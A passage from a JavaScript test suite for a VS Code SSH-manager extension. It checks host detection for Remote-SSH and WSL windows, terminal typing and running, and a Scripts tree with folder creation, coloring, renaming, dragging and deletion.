      assert.deepStrictEqual(zsh.sent, [[e.sessionLine('ls /var/log/*.gz', { family: 'linux', shell: 'zsh' }), false]]);
      assert.ok(packed(zsh.sent[0][0]), 'zsh reads a pattern differently: the one line that sh reads');
      zsh.exitStatus = { code: 0 };
      // a shell that was started in the first one: what VS Code says is in front
      window.activeTerminal = term;
      term.state = front('fish');
      reset();
      w.answers.push(['dialog', 'Type Into Terminal']);
      await type(disk);
      assert.deepStrictEqual(term.sent.at(-1), [e.sessionLine('df -h', { family: 'linux', shell: 'fish' }), false]);
      assert.ok(packed(term.sent.at(-1)[0]), 'fish is not sh');
      delete term.state;
      assert.strictEqual(term.sent.length, sentSoFar + 2);
      const sentHere = term.sent.length;

      // ---- The process id of that terminal is never looked up in this computer's list of processes: long after it was opened it
      // is still the host's terminal, although this computer has a process with that number and no ssh under it.
      later();
      reset();
      await type(disk);
      assert.ok(quiet());
      assert.deepStrictEqual([term.sent.length, term.sent.at(-1)], [sentHere + 1, ['df -h', false]]);
      assert.strictEqual(c.target()?.host, web);
      // the same for one that was noted as a session before: nothing unlinks it
      Date.now = realNow;
      c.noteTerminal(term, 'Store-Web-1');
      await tick();
      later();
      reset();
      await type(disk);
      assert.ok(quiet() && term.sent.length === sentHere + 2);
      assert.strictEqual(c.target()?.terminal, term);
      assert.ok(!w.log.some(line => /session on Store-Web-1 has ended/.test(line)), 'nothing was taken for an ended session');
      Date.now = realNow;

      // ---- a terminal the extension opens itself in that window is a local one, with ssh in it: as before.
      // Running on the window's host still goes through such a terminal.
      for (const told of [true, false]) {
        // `told`: VS Code says that the terminal is on this computer. Without that it is known because the extension opened it.
        w.local.plain = !told;
        w.local.pid = idle();
        window.activeTerminal = term;
        reset();
        await c.run({ id: stay.id });
        assert.ok(quiet(), 'a script that only reads runs without a question, and the host is not asked for: it is the window\'s');
        assert.deepStrictEqual([w.picked.length, w.commands.map(x => x[0])], [0, ['workbench.action.terminal.newLocal']]);
        const own = window.terminals.at(-1);
        assert.strictEqual(window.activeTerminal, own);
        assert.strictEqual(own.sent.length, 1);
        assert.match(own.sent[0][0], /^sh \S+\/scm-[A-Za-z0-9]+\/run$/);
        assert.strictEqual(own.sent[0][1], true, 'the line that starts ssh on this computer is run');
        assert.strictEqual(c.target()?.host, web, 'it stays a session on the host');
        // … until ssh has ended in it: then it is a shell on this computer, and is asked about like one
        later();
        reset();
        await type(disk);
        assert.deepStrictEqual(dialogs().map(x => x.text), ['The active terminal is not connected to Store-Web-1 now.'], `told: ${told}`);
        assert.strictEqual(own.sent.length, 1);
        assert.strictEqual(c.target(), undefined, 'and it is not taken for a terminal of the window\'s host');
        Date.now = realNow;
        own.exitStatus = { code: 0 };
      }
      w.local.plain = false;
      list.dispose();

      // ---- the name without its capital letters, as an address carries it; here VS Code hands out the authority itself
      for (const t of window.terminals) {
        t.exitStatus = { code: 0 };
      }
      Object.defineProperty(vscode.env, 'remoteAuthority', { configurable: true, value: 'ssh-remote+store-web-1' });
      vscode.workspace.workspaceFolders = undefined;
      const lower = w.another();
      term = w.only(w.terminal('bash', bash()));
      assert.strictEqual(lower.target()?.host, web);
      // the address of an open file tells it as well …
      refused(vscode.env);
      vscode.workspace.textDocuments = [{ uri: vscode.Uri.file('/Users/me/notes.txt') }, { uri: remote('ssh-remote+store-db-1', '/etc/hosts') }];
      assert.strictEqual(on(w.another()), 'store-db-1');
      vscode.workspace.textDocuments = undefined;
      // … and so do the address of a tab (a file that is open but was not read in yet) and the window's workspace file
      window.tabGroups.all = [{ tabs: [{ input: {} }, { input: { uri: vscode.Uri.file('/Users/me/notes.txt') } }, { input: { uri: remote('ssh-remote+store-db-1', '/etc/motd') } }] }];
      assert.strictEqual(on(w.another()), 'store-db-1');
      window.tabGroups.all = [];
      assert.strictEqual(w.another().target(), undefined, 'nothing tells it now');
      vscode.workspace.workspaceFile = remote('ssh-remote+store-db-1', '/srv/app.code-workspace');
      assert.strictEqual(on(w.another()), 'store-db-1');
      vscode.workspace.workspaceFile = undefined;

      // ---- a window that was opened from a starred copy in Remote-SSH's own list ("Host ★starred", which this extension
      // writes): the host behind the copy, in both forms a name is carried in
      for (const authority of ['ssh-remote+' + hex({ hostName: '★starred' }), 'ssh-remote+★starred']) {
        vscode.workspace.workspaceFolders = [{ uri: remote(authority) }];
        const star = w.another();
        assert.strictEqual(on(star), 'starred', authority);
        assert.strictEqual(star.target().guessed, undefined);
        reset();
        await typeWith(star, disk);
        assert.ok(quiet());
        assert.deepStrictEqual(term.sent.at(-1), ['df -h', false]);
      }
      vscode.workspace.workspaceFolders = undefined;

      // ---- a window that was opened to an address by hand: the host that points there, as a guess
      vscode.workspace.textDocuments = [{ uri: remote('ssh-remote+203.0.113.30', '/etc/hosts') }];
      const byAddress = w.another();
      assert.strictEqual(on(byAddress), 'files');
      assert.strictEqual(byAddress.target().guessed, true, 'found by where it points, not by its name');
      // typing follows the guess: the text stands in the terminal for the user to read …
      term = w.only(w.terminal('bash', bash()));
      reset();
      await typeWith(byAddress, disk);
      assert.ok(quiet());
      assert.deepStrictEqual(term.sent, [['df -h', false]]);
      // … a run does not: it starts a connection of its own by the host's name, so the host is asked for
      reset();
      const picksBefore = w.picked.length;
      await byAddress.run({ id: stay.id });
      assert.deepStrictEqual([w.picked.length - picksBefore, w.commands.length, quiet()], [1, 0, true]);
      // a host that is reached through another machine is not found by its address at all: behind a jump host the same
      // address can be another server than the one this window went to straight
      vscode.workspace.textDocuments = [{ uri: remote('ssh-remote+10.0.0.5', '/etc/hosts') }];
      const straight = w.another();
      assert.strictEqual(straight.target(), undefined);
      reset();
      await typeWith(straight, disk);
      assert.deepStrictEqual(dialogs().map(x => x.text), [NOT_FROM_HERE]);
      reset();
      await straight.run({ id: stay.id });
      assert.deepStrictEqual([w.picked.length - picksBefore, w.commands.length], [2, 0], 'and a run asks for the host');
      // by its name it is found like any other
      vscode.workspace.textDocuments = [{ uri: remote('ssh-remote+prod-db', '/etc/hosts') }];
      assert.strictEqual(on(w.another()), 'prod-db');
      vscode.workspace.textDocuments = undefined;

      // ---- a host whose system is not known yet: it is looked up as for any host, by ssh on this computer.
      // The stand-in for ssh notes what it is called with, and answers the lookup as an Alpine server would.
      const calls = path.join(dir, 'ssh-calls');
      const answer = ['<N>_NIX', 'k=Linux', 'r=6.6.31-0-virt', 'm=x86_64', 'u=0', 's=/bin/ash', 'p=init', '<N>_FILE /etc/os-release', 'NAME="Alpine Linux"', 'ID=alpine', 'VERSION_ID=3.20.3', '',
        '<N>_EOF', 'c=apk', 'c=rc-service', 'z=1', '<N>_END', ''].join('\n');
      fs.writeFileSync(path.join(w.bin, 'ssh'), `#!${process.execPath}\nconst args = process.argv.slice(2);\nrequire('fs').appendFileSync(${JSON.stringify(calls)}, JSON.stringify(args) + '\\n');\n`
        // where a host points: the same answer as before, so that nothing known about a host is taken for out of date
        + 'if (args.includes(\'-G\')) { process.stdout.write(\'hostname 203.0.113.10\\nuser deploy\\nport 22\\n\'); process.exit(0); }\n'
        + `const word = /echo (SCM[0-9a-f]+)_NIX/.exec(args.at(-1) || '');\nif (!word) { process.exit(255); }\nprocess.stdout.write(${JSON.stringify(answer)}.replace(/<N>/g, word[1]));\n`, { mode: 0o755 });
      vscode.workspace.workspaceFolders = [{ uri: remote('ssh-remote+store-db-1') }];
      const onDb = w.another();
      term = w.only(w.terminal('bash', bash()));
      assert.strictEqual(onDb.target()?.host, db);
      assert.strictEqual(onDb.osOf(db), undefined, 'nothing is known about it yet');
      reset();
      await typeWith(onDb, update);
      const lookups = fs.readFileSync(calls, 'utf8').trim().split('\n').map(line => JSON.parse(line)).filter(args => !args.includes('-G'));
      assert.strictEqual(lookups.length, 1, 'one login, by the ssh of this computer');
      assert.ok(lookups[0].includes('store-db-1') && lookups[0].includes('BatchMode=yes'));
      assert.ok(quiet() && w.said.every(x => x.kind === 'status'), 'no question about the terminal, and nothing else said');
      assert.deepStrictEqual(term.sent, [['apk update', false]], 'the text for what the lookup found');
      assert.strictEqual(onDb.systemLabel(onDb.hostByName('store-db-1')), 'Alpine 3.20 · apk', 'and it is known from now on');
      // the config was written (the system is kept with the host), so the hosts are new objects from here on: they are told by name

      // ---- a Remote-SSH window whose host is not in the config: asked as before
      vscode.workspace.workspaceFolders = [{ uri: remote('ssh-remote+' + hex({ hostName: 'Elsewhere', user: 'deploy' })) }];
      const elsewhere = w.another();
      term = w.only(w.terminal('bash', bash(), idle()));
      assert.strictEqual(elsewhere.target(), undefined);
      reset();
      await typeWith(elsewhere, disk);
      assert.deepStrictEqual(dialogs().map(x => [x.text, x.buttons]), [[NOT_FROM_HERE, ['Run on a Host…', 'Type Into the Active Terminal Anyway', DONT_ASK]]]);
      assert.deepStrictEqual(term.sent, []);
      reset();
      w.answers.push(['dialog', 'Type Into the Active Terminal Anyway'], ['dialog', 'Type Into Terminal']);
      await typeWith(elsewhere, steps);
      assert.strictEqual(unpacked(term.sent[0][0]), e.buildPayload('cd /srv\nif [ -d app ]; then ls -la app; fi', { family: 'unknown', mode: 'session' }), 'for no system in particular');
      // the host is added to the config: the window is that host's from then on, and the line above the list is told
      let told2 = 0;
      const listening = elsewhere.onDidChangeTarget(() => told2++);
      fs.appendFileSync(path.join(dir, 'config'), '\n#@host os=debian:12:apt:x64:systemd:bash\nHost Elsewhere\n    HostName 203.0.113.40\n');
      w.store.reload();
      assert.ok(told2 >= 1, 'a change of the config has the target drawn again');
      assert.strictEqual(on(elsewhere), 'Elsewhere');
      reset();
      await typeWith(elsewhere, disk);
      assert.ok(quiet());
      assert.deepStrictEqual(term.sent.at(-1), ['df -h', false]);
      listening.dispose();

      // ---- a window of another kind (WSL here): as before, its terminals belong to no host of the config …
      vscode.env.remoteName = 'wsl';
      vscode.workspace.workspaceFolders = [{ uri: remote('wsl+Store-Web-1') }];
      const wsl = w.another();
      term = w.only(w.terminal('bash', bash(), idle()));
      assert.strictEqual(wsl.target(), undefined);
      reset();
      await typeWith(wsl, disk);
      assert.deepStrictEqual(dialogs().map(x => x.text), [NOT_FROM_HERE]);
      assert.deepStrictEqual(term.sent, []);
      // … and "Type into Terminal" on a host's row does not take them for that host's
      reset();
      await typeWith(wsl, disk, { hosts: [wsl.hostByName('Store-Web-1')] });
      await tick();
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text]), [['message', 'There is no open terminal to Store-Web-1 to type into.']]);
      // one of them that was noted as a session is not looked up among this computer's processes either
      wsl.noteTerminal(term, 'Store-Web-1');
      await tick();
      later();
      reset();
      await typeWith(wsl, disk);
      assert.ok(quiet());
      assert.deepStrictEqual(term.sent, [['df -h', false]]);
      assert.strictEqual(wsl.target()?.terminal, term);
      Date.now = realNow;
      // a local terminal the extension opened there keeps its rule: ssh has ended in it, so it is a shell on this computer again
      w.local.pid = idle();
      reset();
      await wsl.run({ id: stay.id }, { hosts: [wsl.hostByName('Store-Web-1')] });
      const ownWsl = window.terminals.at(-1);
      assert.strictEqual(wsl.target()?.terminal, ownWsl);
      await tick();
      // Only that terminal is kept by its process id for after Reload Window: the number of a terminal on the remote says nothing here.
      assert.deepStrictEqual(Object.keys(w.stateOf(wsl).get('scripts.terminals')), [String(w.local.pid)]);
      // After a reload, a terminal on the remote that happens to have that number, and that name, is not taken for the session.
      const twin = open('zsh', handed({ executable: '/bin/zsh' }), w.local.pid);
      const again = w.reloaded(wsl);
      await tick();
      await tick();
      assert.strictEqual(again.target(), undefined);
      twin.exitStatus = { code: 0 };
      window.activeTerminal = ownWsl;
      later();
      reset();
      await typeWith(wsl, disk);
      assert.deepStrictEqual(dialogs().map(x => x.text), ['The active terminal is not connected to Store-Web-1 now.']);
      Date.now = realNow;

      // ---- a Remote-SSH window with no folder and no file open says nothing about its host: asked as before, also when it
      // was opened from here. Nothing is kept about it, with the window or for a window to come.
      vscode.env.remoteName = 'ssh-remote';
      vscode.workspace.workspaceFolders = undefined;
      const address = 'ssh-remote+' + hex({ hostName: 'Store-Web-1' });
      const learns = {
        'a file of the server is opened': () => {
          vscode.workspace.textDocuments = [{ uri: remote(address, '/etc/hosts') }];
          events.document.fire(vscode.workspace.textDocuments[0]);
        },
        'a tab with a file of the server': () => {
          window.tabGroups.all = [{ tabs: [{ input: { uri: remote(address, '/etc/hosts') } }] }];
          events.tabs.fire({});
        },
        'a folder of the server is added': () => {
          vscode.workspace.workspaceFolders = [{ uri: remote(address) }];
          events.folders.fire({});
        },
        'a terminal is opened in a folder of the server': () => {
          events.terminal.fire(open('bash', handed({ executable: '/bin/bash', cwd: remote(address, '/var/log') })));
        },
      };
      for (const [what, happens] of Object.entries(learns)) {
        vscode.workspace.textDocuments = undefined;
        vscode.workspace.workspaceFolders = undefined;
        window.tabGroups.all = [];
        term = w.only(w.terminal('bash', bash()));
        const silent = w.another();
        await tick();
        assert.strictEqual(silent.target(), undefined, what);
        reset();
        await typeWith(silent, disk);
        assert.deepStrictEqual(dialogs().map(x => x.text), [NOT_FROM_HERE], 'asked as before');
        assert.deepStrictEqual(w.stateOf(silent).keys().filter(key => /window/i.test(key)), [], what);
        // once the window holds something of the server its host is known, and the line above the list is told at that moment
        let changes = 0;
        const sub = silent.onDidChangeTarget(() => changes++);
        events.document.fire({ uri: vscode.Uri.file('/Users/me/notes.txt') });
        assert.deepStrictEqual([silent.target(), changes], [undefined, 0], 'a file of this computer tells nothing');
        happens();
        assert.deepStrictEqual([on(silent), changes], ['Store-Web-1', 1], what);
        // told once: the host of a window does not change
        events.document.fire({ uri: remote(address, '/etc/passwd') });
        events.tabs.fire({});
        assert.strictEqual(changes, 1, what);
        reset();
        await typeWith(silent, disk);
        assert.ok(quiet(), what);
        sub.dispose();
      }
      // a window of another kind does not look at any of this
      vscode.env.remoteName = 'wsl';
      vscode.workspace.textDocuments = undefined;
      vscode.workspace.workspaceFolders = undefined;
      window.tabGroups.all = [];
      const other = w.another();
      let stirred = 0;
      other.onDidChangeTarget(() => stirred++);
      learns['a file of the server is opened']();
      term.state = front('bash');
      events.terminalState.fire(term);
      assert.deepStrictEqual([other.target(), stirred], [undefined, 0]);
    } finally {
      Date.now = realNow;
      w.close();
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }]);
}

// (the stand-in for the editor makes a stand-in for ssh, which is a #! file)
if (POSIX) {
  waiting.push(['the Scripts list: folders in folders, their commands, dragging, and no line above the list while no host is in front', async () => {
    const dir = tmp();
    const w = typingWorld(dir, {
      setup: v => {
        v.ThemeIcon = class { constructor(id, color) { this.id = id; this.color = color; } };
        v.ThemeColor = class { constructor(id) { this.id = id; } };
        v.TreeItem = class { constructor(label, state) { this.label = label; this.collapsibleState = state; } };
        v.TreeItemCollapsibleState = { None: 0, Collapsed: 1, Expanded: 2 };
        v.MarkdownString = class { constructor() { this.value = ''; } appendMarkdown(t) { this.value += t; return this; } };
        v.DataTransferItem = class { constructor(value) { this.value = value; } asString() { return Promise.resolve(this.value); } };
      },
    });
    try {
      const c = w.controller;
      const { ScriptsTree, createScriptsView, FOLDER_THEME_COLORS } = require('../out/scriptsTree');
      const actions = require('../out/scriptFolderActions');
      const reset = () => { w.said.length = 0; w.answers.length = 0; };
      const told = () => w.said.filter(x => x.kind === 'message').map(x => x.text);
      const put = async o => (await c.put({ body: 'true', ...o })).script;
      const dig = await put({ name: 'dig', folder: 'Network/DNS' });
      const ping = await put({ name: 'ping', folder: 'Network' });
      const top = await put({ name: 'top' });
      const tree = new ScriptsTree(c);
      /** the rows as text, each folder with what is in it */
      const rows = node => tree.getChildren(node).map(n => (n.type === 'folder' ? { [n.name]: rows(n) } : n.type === 'script' ? n.script.name : 'Favorites'));
      const folderRow = path => ({ type: 'folder', path, name: path.split('/').pop() });
      const scriptRow = s => ({ type: 'script', script: c.get(s.id) });
      const item = path => tree.getTreeItem(folderRow(path));
      const where = () => Object.fromEntries(c.scripts().map(s => [s.name, s.folder]));
      assert.deepStrictEqual(rows(), [{ Network: [{ DNS: ['dig'] }, 'ping'] }, 'top']);
      assert.deepStrictEqual([item('Network').description, item('Network/DNS').description, item('Network').contextValue, item('Network/DNS').id], ['2', '1', 'scriptFolder', 'f|network/dns']);
      assert.deepStrictEqual(tree.getChildren()[0], { type: 'folder', path: 'Network', name: 'Network' });
      assert.strictEqual(tree.getChildren({ type: 'folder', path: 'Gone', name: 'Gone' }).length, 0);

      // ---- New Folder…: an empty folder, at the top or in a folder
      w.answers.push(['box', ' Tools ']);
      await actions.newFolder(c);
      assert.deepStrictEqual([rows(), item('Tools').description], [[{ Network: [{ DNS: ['dig'] }, 'ping'] }, { Tools: [] }, 'top'], 'empty']);
      assert.deepStrictEqual(JSON.parse(fs.readFileSync(c.filePath(), 'utf8')).folders.Tools.color, undefined);
      for (const [name, why] of [['tools', 'There is already a folder “Tools” here.'], ['a/b', 'A folder name cannot have a “/” in it.'], ['  ', 'Enter a name for the folder.']]) {
        reset();
        w.answers.push(['box', name]);
        await actions.newFolder(c);
        assert.deepStrictEqual(told(), [why]);
      }
      reset();
      await actions.newFolder(c);
      assert.deepStrictEqual([told(), c.folders()], [[], ['Network', 'Network/DNS', 'Tools']], 'Esc: no folder');
      w.answers.push(['box', 'Mail']);
      await actions.newFolder(c, 'network');
      assert.deepStrictEqual(c.folders(), ['Network', 'Network/DNS', 'Network/Mail', 'Tools']);
      assert.strictEqual(w.said.find(x => x.kind === 'box').prompt, 'Name of the folder');

      // ---- Set Folder Color…
      reset();
      w.answers.push(['list', p => p.items.find(i => i.label === 'Blue')]);
      await actions.colorFolder(c, 'Network');
      assert.deepStrictEqual(w.said[0].items.map(i => i.label), ['Red', 'Orange', 'Yellow', 'Green', 'Blue', 'Purple', 'Pink', 'Gray', 'No Color']);
      assert.deepStrictEqual([item('Network').iconPath.id, item('Network').iconPath.color.id, item('Tools').iconPath.color], ['folder', 'charts.blue', undefined]);
      assert.deepStrictEqual(Object.keys(FOLDER_THEME_COLORS), [...t.FOLDER_COLORS]);
      w.answers.push(['list', p => p.items.find(i => i.label === 'No Color')]);
      await actions.colorFolder(c, 'Network');
      assert.strictEqual(item('Network').iconPath.color, undefined);
      w.answers.push(['list', p => p.items.find(i => i.label === 'Pink')]);
      await actions.colorFolder(c, 'Network');

      // ---- Rename Folder…: its folders and scripts go along, and so does its color
      reset();
      w.answers.push(['box', 'Net']);
      await actions.renameFolder(c, 'Network');
      assert.deepStrictEqual([where(), c.folders()], [{ dig: 'Net/DNS', ping: 'Net', top: undefined }, ['Net', 'Net/DNS', 'Net/Mail', 'Tools']]);
      assert.strictEqual(item('Net').iconPath.color.id, 'terminal.ansiBrightMagenta');
      w.answers.push(['box', 'tools']);
      await actions.renameFolder(c, 'Net');
      assert.deepStrictEqual([told(), c.folders()[0]], [['There is already a folder “Tools” here.'], 'Net']);
      reset();
      await actions.renameFolder(c, 'Nowhere');
      assert.deepStrictEqual(told(), ['That folder is no longer there.']);

      // ---- dragging
      const drop = async (sources, target) => {
        const held = new Map();
        const data = { set: (k, v) => held.set(k, v), get: k => held.get(k) };
        tree.handleDrag(sources, data);
        reset();
        await tree.handleDrop(target, data);
      };
      // scripts onto a folder, several at once
      await drop([scriptRow(top), scriptRow(ping)], folderRow('Tools'));
      assert.deepStrictEqual([where(), told()], [{ dig: 'Net/DNS', ping: 'Tools', top: 'Tools' }, []]);
      // onto a script in a folder: into that folder
      await drop([scriptRow(top)], scriptRow(dig));
      assert.strictEqual(where().top, 'Net/DNS');
      // onto empty space: out of every folder; the folder that is empty now stays
      await drop([scriptRow(top), scriptRow(ping)], undefined);
      assert.deepStrictEqual([where(), c.folders()], [{ dig: 'Net/DNS', ping: undefined, top: undefined }, ['Net', 'Net/DNS', 'Net/Mail', 'Tools']]);
      // onto "Favorites": a favorite, in the folder it was in
      await drop([scriptRow(dig)], { type: 'favorites' });
      assert.deepStrictEqual([c.get(dig.id).fav, where().dig], [true, 'Net/DNS']);
      // a folder into itself, or into a folder of its own: refused, in a few words
      const before = fs.readFileSync(c.filePath(), 'utf8');
      await drop([folderRow('Net')], folderRow('Net/DNS'));
      assert.deepStrictEqual([told(), fs.readFileSync(c.filePath(), 'utf8')], [['A folder cannot be moved into itself or into one of its own folders.'], before]);
      await drop([folderRow('Net')], folderRow('Net'));
      assert.deepStrictEqual([told(), fs.readFileSync(c.filePath(), 'utf8')], [[], before], 'let go over itself: nothing happens, and nothing is said');
      await drop([folderRow('Net/DNS')], folderRow('Net'));
      assert.deepStrictEqual([told(), fs.readFileSync(c.filePath(), 'utf8')], [[], before], 'it is in that folder already');
      // a folder onto a folder: into it, with what it holds
      await drop([folderRow('Tools')], folderRow('Net/DNS'));
      assert.deepStrictEqual([told(), c.folders()], [[], ['Net', 'Net/DNS', 'Net/DNS/Tools', 'Net/Mail']]);
      // deeper than folders can be: refused
      w.answers.push(['box', 'Deep']);
      await actions.newFolder(c);
      w.answers.push(['box', 'Er']);
      await actions.newFolder(c, 'Deep');
      await drop([folderRow('Net')], folderRow('Deep/Er'));
      assert.deepStrictEqual([told(), c.folders()], [['Folders can be at most 4 levels deep.'], ['Deep', 'Deep/Er', 'Net', 'Net/DNS', 'Net/DNS/Tools', 'Net/Mail']]);
      // a folder with a script of it, onto another folder: the script stays in its folder
      await drop([folderRow('Net/DNS'), scriptRow(dig), scriptRow(ping)], folderRow('Deep'));
      assert.deepStrictEqual([where(), c.folders()], [{ dig: 'Deep/DNS', ping: 'Deep', top: undefined }, ['Deep', 'Deep/DNS', 'Deep/DNS/Tools', 'Deep/Er', 'Net', 'Net/Mail']]);
      // a folder onto empty space: out of the folder it is in
      await drop([folderRow('Deep/DNS')], undefined);
      assert.deepStrictEqual(where(), { dig: 'DNS', ping: 'Deep', top: undefined });
      // the level of "New Subfolder…" is checked before a name is asked for
      await drop([folderRow('DNS')], folderRow('Deep/Er'));
      assert.deepStrictEqual(c.folders(), ['Deep', 'Deep/Er', 'Deep/Er/DNS', 'Deep/Er/DNS/Tools', 'Net', 'Net/Mail']);
      reset();
      await actions.newFolder(c, 'Deep/Er/DNS/Tools');
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text]), [['message', 'Folders can be at most 4 levels deep.']]);

      // ---- Delete Folder…: asks when the folder holds something, and deletes no script
      reset();
      await actions.deleteFolder(c, 'Deep');
      assert.deepStrictEqual(w.said.map(x => [x.kind, x.text, x.detail, x.buttons]), [['dialog', 'Delete the folder “Deep”?',
        'It holds 2 scripts. They are not deleted: they move out of the folder, to the top of the list. The 3 folders in it are deleted with it.', ['Move Scripts Out and Delete Folder']]]);
      assert.strictEqual(c.folders().length, 6, 'Esc: nothing is deleted');
      reset();
      await actions.deleteFolder(c, 'Deep/Er/DNS');
      assert.strictEqual(w.said[0].detail, 'It holds 1 script. It is not deleted: it moves to the folder “Deep › Er”. The folder in it is deleted with it.');
      w.answers.push(['dialog', 'Move Scripts Out and Delete Folder']);
      await actions.deleteFolder(c, 'Deep');
      assert.deepStrictEqual([where(), c.folders(), c.scripts().length], [{ dig: undefined, ping: undefined, top: undefined }, ['Net', 'Net/Mail'], 3]);
      // a folder that only holds folders
      reset();
      await actions.deleteFolder(c, 'Net');
      assert.deepStrictEqual(w.said.map(x => [x.detail, x.buttons]), [['The folder in it is deleted with it.', ['Delete Folder']]]);
      // an empty one goes without a question
      reset();
      await actions.deleteFolder(c, 'Net/Mail');
      assert.deepStrictEqual([w.said, c.folders()], [[], ['Net']]);
      await actions.deleteFolder(c, 'Net');
      assert.deepStrictEqual([c.folders(), rows()], [[], ['Favorites', 'dig', 'ping', 'top']]);
      const file = JSON.parse(fs.readFileSync(c.filePath(), 'utf8'));
      assert.deepStrictEqual([file.folders, Object.keys(file.deletedFolders).includes('net')], [undefined, true]);

      // ---- the view: several rows can be picked, and with no host in front there is no line above the list
      const view = { visible: true, description: undefined, message: 'old', dispose() {} };
      let shown;
      let options;
      view.onDidChangeVisibility = fn => { shown = fn; return { dispose() {} }; };
      w.window.createTreeView = (id, o) => { options = o; return view; };
      const list = createScriptsView({}, c);
      shown();
      assert.deepStrictEqual([options.canSelectMany, options.dragAndDropController === list.tree, view.message, view.description], [true, true, undefined, undefined]);
      list.dispose();
      tree.dispose();
      const pkg = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'package.json'), 'utf8'));
      assert.ok(!JSON.stringify([pkg.contributes.viewsWelcome, pkg.contributes.views]).includes('Open a terminal to a host'));
      // every folder command is declared, and has a place in a menu of the list
      const ids = ['sshManager.newScriptFolder', 'sshManager.scriptFolderNewSub', 'sshManager.scriptFolderRename', 'sshManager.scriptFolderColor', 'sshManager.scriptFolderDelete'];
      const menus = [...pkg.contributes.menus['view/title'], ...pkg.contributes.menus['view/item/context']].filter(x => /sshManager\.scripts\b/.test(x.when)).map(x => x.command);
      for (const id of ids) {
        assert.ok(pkg.contributes.commands.some(x => x.command === id) && menus.includes(id), id);
      }
    } finally {
      w.close();
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }]);
}

(async () => {
  for (const [name, fn] of waiting) {
    await fn();
    n++;
    console.log('  ok  ' + name);
  }
  console.log(`\n${n} tests passed`);
})().catch(err => { console.error(err); process.exit(1); });
